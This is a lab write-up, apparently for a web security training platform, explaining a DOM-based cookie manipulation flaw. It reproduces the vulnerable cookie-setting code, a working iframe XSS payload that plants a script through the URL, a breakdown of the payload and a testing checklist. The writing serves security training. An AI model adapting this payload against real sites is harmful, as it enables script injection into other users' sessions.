## Lab

- Vulnerability: `DOM-based client-side cookie manipulation`
    
- Goal: Inject a cookie that causes XSS on a different page and execute `print()`.
    
- Requirement: Use the exploit server to direct the victim to the required pages.
    

## Vulnerable Code

In the product page, I found:

```javascript
document.cookie = 'lastViewedProduct=' + window.location + '; SameSite=None; Secure'
```

### Analysis

The application stores the current URL in the `lastViewedProduct` cookie.

```text
window.location
      ↓
lastViewedProduct
```

For example:

```text
/product?productId=1
```

becomes:

```text
lastViewedProduct=https://LAB/product?productId=1
```

The important point is that `window.location` is attacker-controlled.

---

## Vulnerability Flow

```text
Attacker-controlled URL
        ↓
window.location
        ↓
lastViewedProduct cookie
        ↓
Last viewed product
        ↓
Cookie value is reflected into the page
        ↓
HTML injection
        ↓
XSS
        ↓
print()
```

The vulnerability is caused by trusting the URL when creating the client-side cookie and later using that cookie value in another page.

---

## Exploit

The successful exploit was:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=1&'><script>print()</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net';window.x=1;">
</iframe>
```

## Payload Breakdown

### 1. Load the vulnerable product page

```text
/product?productId=1
```

The valid `productId=1` is kept intact.

### 2. Inject the XSS payload

```text
&'><script>print()</script>
```

The `&` keeps the existing `productId` parameter valid while adding the attacker-controlled content to the URL.

The resulting `window.location` contains:

```html
'><script>print()</script>
```

and this becomes part of:

```text
lastViewedProduct
```

### 3. Use the iframe `onload`

```javascript
onload="if(!window.x)this.src='https://LAB';window.x=1;"
```

After the product page loads and the cookie is created, the iframe navigates to the lab's home page.

The `window.x` check prevents the redirect from repeatedly triggering.

---

## Why the Exploit Works

The vulnerable code:

```javascript
document.cookie = 'lastViewedProduct=' + window.location + '; SameSite=None; Secure'
```

takes the entire current URL and stores it in the cookie.

The malicious URL contains:

```html
'><script>print()</script>
```

So the cookie contains attacker-controlled HTML/JavaScript.

When the application later uses `lastViewedProduct` for the **Last viewed product** functionality, the injected markup is interpreted as HTML instead of being safely encoded.

This results in:

```text
lastViewedProduct
        ↓
'><script>print()</script>
        ↓
HTML injection
        ↓
JavaScript execution
        ↓
print()
```

## Key Takeaways

- `document.cookie` can be a source of DOM/client-side vulnerabilities when its value is attacker-controlled.
    
- `window.location` should be treated as untrusted input.
    
- Trace the complete flow from **source → cookie → sink**.
    
- A cookie can be used as a bridge between two different pages.
    
- When testing DOM XSS, identify where the value is eventually inserted into the DOM.
    
- Keeping a valid parameter such as `productId=1` can be important when injecting additional content into the URL.
    
- The exploit server can be used to control the victim's navigation and execute a multi-step exploit.
    

## Burp / Testing Checklist

-  Find JavaScript that writes user-controlled data into `document.cookie`.
    
-  Identify the cookie name.
    
-  Determine where the cookie is used on another page.
    
-  Identify the DOM/HTML sink.
    
-  Test whether the cookie value is HTML-escaped.
    
-  Construct a payload that preserves required parameters.
    
-  Use the exploit server to control the victim's navigation.
    
-  Confirm XSS execution with `print()`.
    

## Final Payload

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=1&'><script>print()</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net';window.x=1;">
</iframe>
```

## Result

Lab solved successfully by manipulating the `lastViewedProduct` client-side cookie and triggering DOM-based XSS to execute:

```javascript
print()
```